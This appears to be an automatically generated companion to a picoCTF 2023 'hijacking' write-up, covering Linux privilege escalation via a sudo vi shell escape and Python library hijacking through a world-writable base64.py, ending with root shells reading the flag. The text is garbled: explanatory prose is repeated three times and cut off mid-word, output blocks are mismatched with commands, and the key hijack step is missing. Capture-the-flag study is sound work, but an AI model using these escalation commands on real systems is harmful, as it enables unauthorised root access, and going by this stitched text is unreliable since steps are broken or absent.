# hijacking

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1DCF9D06AD9FC1D0`
> Repository: siunam321/CTF-Writeups
> Original path: picoCTF-2023/Binary-Exploitation/hijacking/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/picoCTF-2023/Binary-Exploitation/hijacking/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for hijacking and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Find the flag
- Unintended solution
- Intended solution

## Tools

python, strings, file

## Phases

### analysis: Background

Author: Theoneste Byagutangaza Description Getting root access can allow you to read the flag. Luckily there is a python file that you might like to play with. Through Social engineering, we've got the credentials to use on the server. SSH is running on the server.

**Expected:** saturn.picoctf.net 52563
Username: picoctf
Password: <REDACTED_SECRET>

### flag_recovery: Find the flag

In this challenge, we can SSH into the instance machine: First, let's check our sudo permission: In here, we can *run /usr/bin/vi as root* but require our user's password. Then, we can also run /usr/bin/python3 /home/picoctf/.server.py as root without password. Note: There are 2 ways to escalate to root privilege.

```bash
picoctf@challenge:~$ sudo -l
Matching Defaults entries for picoctf on challenge:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User picoctf may run the following commands on challenge:
    (ALL) /usr/bin/vi
    (root) NOPASSWD: /usr/bin/python3 /home/picoctf/.server.py
```

**Expected:** ┌[siunam♥earth]-(~/ctf/picoCTF-2023/Binary-Exploitation/babygame01)-[2023.03.17|17:55:28(HKT)]
└> ssh -p 52563 picoctf@saturn.picoctf.net
picoctf@saturn.picoctf.net's password: 
<REDACTED_SECRET>
picoctf@challenge:~$ whoami;hostname;id
picoctf
challenge
uid=1000(picoctf) gid=1000(picoctf) groups=1000(picoctf)

### exploitation: Unintended solution

According to GTFOBins, we can spawn a shell via: Boom! I'm root! Let's cat the flag! Flag: <REDACTED_FLAG>

```bash
# ls -lah /root
total 12K
drwx------ 1 root root   23 Mar 16 02:08 .
drwxr-xr-x 1 root root   51 Mar 17 10:06 ..
-rw-r--r-- 1 root root 3.1K Dec  5  2019 .bashrc
-rw-r--r-- 1 root root   43 Mar 16 02:08 .flag.txt
-rw-r--r-- 1 root root  161 Dec  5  2019 .profile
# cat /root/.flag.txt
<REDACTED_FLAG>
```

**Expected:** picoctf@challenge:~$ sudo /usr/bin/vi -c ':!/bin/sh' /dev/null
[sudo] password for picoctf: 

# id
uid=0(root) gid=0(root) groups=0(root)

### exploitation: Intended solution

Now, let's look at the home directory! In here, we see there's a Python script file called .server.py: It just pinging picoctf.org, and base64 encode the host. Nothing weird. According to this challenge's title, it's called "hijacking", which let me think this is about "*Python library hijacking*". Now, *what if we hijack the base64 library?* :D Note: You can read this Medium post for more information. Let's find where does the base64 lives: Hmm... Nevermind, we can still find it in /usr/lib/pyt

```py
import base64
import os
import socket
ip = 'picoctf.org'
response = os.system("ping -c 1 " + ip)
#saving ping details to a variable
host_info = socket.gethostbyaddr(ip) 
#getting IP from a domaine
host_info_to_str = str(host_info[2])
host_info = base64.b64encode(host_info_to_str.encode('ascii'))
print("Hello, this is a part of information gathering",'Host: ', host_info)
```

**Expected:** picoctf@challenge:~$ ls -lah
total 24K
drwxr-xr-x 1 picoctf picoctf   80 Mar 17 09:55 .
drwxr-xr-x 1 root    root      21 Mar 16 02:08 ..
-rw------- 1 picoctf picoctf  468 Mar 17 09:55 .bash_history
-rw-r--r-- 1 picoctf picoctf  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 picoctf picoctf 3.7K Feb 25  2020 .bashrc
drwx------ 2 picoctf picoctf   34 Mar 17 09:51 .cache
-rw-r--r-- 1 picoctf picoctf  807 Feb 25  2020 .profile
-rw------- 1 picoctf picoctf    0 Mar 17 09:53 .python_history
-rw-r--r-- 1 root    root     375 Mar 16 01:30 .server.py
-rw------- 1 picoctf picoctf  817 Mar 17 09:53 .viminfo
...
picoctf@challenge:~$ ls -lah /usr/lib/python3.8/
[...]
-rwxrwxrwx 1 root root  20K Nov 14 12:59 base64.py
[...]
...
picoctf@challenge:~$ /bin/bash -p
bash-5.0# whoami;hostname;id
root
challenge
uid=1000(picoctf) gid=1000(picoctf) euid=0(root) egid=0(root) groups=0(root),1000(picoctf)
bash-5.0# cat /root/.flag.txt 
<REDACTED_FLAG>

### exploitation: Intended solution (command 2)

Now, let's look at the home directory! In here, we see there's a Python script file called .server.py: It just pinging picoctf.org, and base64 encode the host. Nothing weird. According to this challenge's title, it's called "hijacking", which let me think this is about "*Python library hijacking*". Now, *what if we hijack the base64 library?* :D Note: You can read this Medium post for more information. Let's find where does the base64 lives: Hmm... Nevermind, we can still find it in /usr/lib/pyt

```bash
picoctf@challenge:~$ locate base64.py
-bash: locate: command not found
```

**Expected:** picoctf@challenge:~$ ls -lah
total 24K
drwxr-xr-x 1 picoctf picoctf   80 Mar 17 09:55 .
drwxr-xr-x 1 root    root      21 Mar 16 02:08 ..
-rw------- 1 picoctf picoctf  468 Mar 17 09:55 .bash_history
-rw-r--r-- 1 picoctf picoctf  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 picoctf picoctf 3.7K Feb 25  2020 .bashrc
drwx------ 2 picoctf picoctf   34 Mar 17 09:51 .cache
-rw-r--r-- 1 picoctf picoctf  807 Feb 25  2020 .profile
-rw------- 1 picoctf picoctf    0 Mar 17 09:53 .python_history
-rw-r--r-- 1 root    root     375 Mar 16 01:30 .server.py
-rw------- 1 picoctf picoctf  817 Mar 17 09:53 .viminfo
...
picoctf@challenge:~$ ls -lah /usr/lib/python3.8/
[...]
-rwxrwxrwx 1 root root  20K Nov 14 12:59 base64.py
[...]
...
picoctf@challenge:~$ /bin/bash -p
bash-5.0# whoami;hostname;id
root
challenge
uid=1000(picoctf) gid=1000(picoctf) euid=0(root) egid=0(root) groups=0(root),1000(picoctf)
bash-5.0# cat /root/.flag.txt 
<REDACTED_FLAG>

### exploitation: Intended solution (command 3)

Now, let's look at the home directory! In here, we see there's a Python script file called .server.py: It just pinging picoctf.org, and base64 encode the host. Nothing weird. According to this challenge's title, it's called "hijacking", which let me think this is about "*Python library hijacking*". Now, *what if we hijack the base64 library?* :D Note: You can read this Medium post for more information. Let's find where does the base64 lives: Hmm... Nevermind, we can still find it in /usr/lib/pyt

```bash
-rwxrwxrwx
```

**Expected:** picoctf@challenge:~$ ls -lah
total 24K
drwxr-xr-x 1 picoctf picoctf   80 Mar 17 09:55 .
drwxr-xr-x 1 root    root      21 Mar 16 02:08 ..
-rw------- 1 picoctf picoctf  468 Mar 17 09:55 .bash_history
-rw-r--r-- 1 picoctf picoctf  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 picoctf picoctf 3.7K Feb 25  2020 .bashrc
drwx------ 2 picoctf picoctf   34 Mar 17 09:51 .cache
-rw-r--r-- 1 picoctf picoctf  807 Feb 25  2020 .profile
-rw------- 1 picoctf picoctf    0 Mar 17 09:53 .python_history
-rw-r--r-- 1 root    root     375 Mar 16 01:30 .server.py
-rw------- 1 picoctf picoctf  817 Mar 17 09:53 .viminfo
...
picoctf@challenge:~$ ls -lah /usr/lib/python3.8/
[...]
-rwxrwxrwx 1 root root  20K Nov 14 12:59 base64.py
[...]
...
picoctf@challenge:~$ /bin/bash -p
bash-5.0# whoami;hostname;id
root
challenge
uid=1000(picoctf) gid=1000(picoctf) euid=0(root) egid=0(root) groups=0(root),1000(picoctf)
bash-5.0# cat /root/.flag.txt 
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `picoCTF-2023/Binary-Exploitation/hijacking/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/picoCTF-2023/Binary-Exploitation/hijacking/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
